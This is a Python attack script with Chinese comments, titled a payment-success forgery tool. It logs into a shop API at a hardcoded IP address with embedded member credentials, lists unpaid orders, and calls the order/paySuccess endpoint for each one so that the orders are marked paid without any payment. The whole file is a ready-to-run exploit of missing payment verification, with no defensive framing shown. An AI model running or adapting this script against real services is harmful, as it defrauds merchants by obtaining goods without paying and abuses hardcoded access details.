"""
流程：
1) 登录账号
2) 拉取待支付订单列表（status=0）
3) 对每个订单调用 /order/paySuccess?orderId=xxx&payType=1
4) 打印结果
默认：BASE_URL=http://8.155.35.211:8090/app  账号 member/member123
"""
import sys
import time
import requests
from typing import List, Dict, Any


class PaySuccessForgery:
    def __init__(self, base_url: str):
        self.base_url = base_url.rstrip('/')
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0',
            'Accept': 'application/json'
        })

    def log(self, msg: str, level: str = 'INFO') -> None:
        prefix = {'INFO': '[+]', 'WARN': '[*]', 'ERROR': '[-]', 'SUCCESS': '[+]'}
        ts = time.strftime('%H:%M:%S', time.localtime())
        print(f"{prefix.get(level, '[+]')} {ts} {msg}")

    def login(self, username: str, password: str) -> bool:
        url = f"{self.base_url}/sso/login"
        r = self.session.post(url, data={'username': username, 'password': password}, timeout=10)
        self.log(f"登录HTTP {r.status_code}")
        if r.status_code != 200:
            self.log(r.text[:200], 'ERROR')
            return False
        j = r.json()
        if j.get('code') == 200 and j.get('data') and j['data'].get('token'):
            token = j['data']['token']
            token_head = j['data'].get('tokenHead', 'Bearer ')
            self.session.headers['Authorization'] = f"{token_head}{token}"
            self.log("登录成功", 'SUCCESS')
            return True
        self.log(str(j), 'ERROR')
        return False

    def list_orders(self, status: int = 0, page_num: int = 1, page_size: int = 10) -> List[Dict[str, Any]]:
        url = f"{self.base_url}/order/list?status={status}&pageNum={page_num}&pageSize={page_size}"
        r = self.session.get(url, timeout=10)
        self.log(f"订单列表HTTP {r.status_code}")
        if r.status_code == 200 and r.json().get('code') == 200:
            data = r.json().get('data') or {}
            return data.get('list') or []
        self.log(r.text[:200], 'WARN')
        return []

    def forge_pay_success(self, order_id: int, pay_type: int = 1) -> bool:
        url = f"{self.base_url}/order/paySuccess"
        r = self.session.post(url, data={'orderId': order_id, 'payType': pay_type}, timeout=10)
        self.log(f"paySuccess HTTP {r.status_code} {r.text[:200]}")
        return r.status_code == 200 and r.json().get('code') == 200

    def run(self, username: str, password: str, max_count: int = 10) -> None:
        if not self.login(username, password):
            return
        orders = self.list_orders(status=0, page_num=1, page_size=max_count)
        if not orders:
            self.log("未找到待支付订单", 'WARN')
            return
        success, fail = 0, 0
        for od in orders:
            oid = od.get('id')
            if not oid:
                continue
            ok = self.forge_pay_success(oid, 1)
            if ok:
                success += 1
            else:
                fail += 1
        self.log(f"伪造支付完成: 成功={success}, 失败={fail}", 'SUCCESS')


def main():
    BASE_URL = "http://8.155.35.211:8090/app"
    if len(sys.argv) > 1:
        BASE_URL = sys.argv[1]
    print(f"目标: {BASE_URL}")

    USERNAME = "member"
    PASSWORD = "member123"

    tool = PaySuccessForgery(BASE_URL)
    tool.run(USERNAME, PASSWORD, max_count=10)


if __name__ == '__main__':
    main()


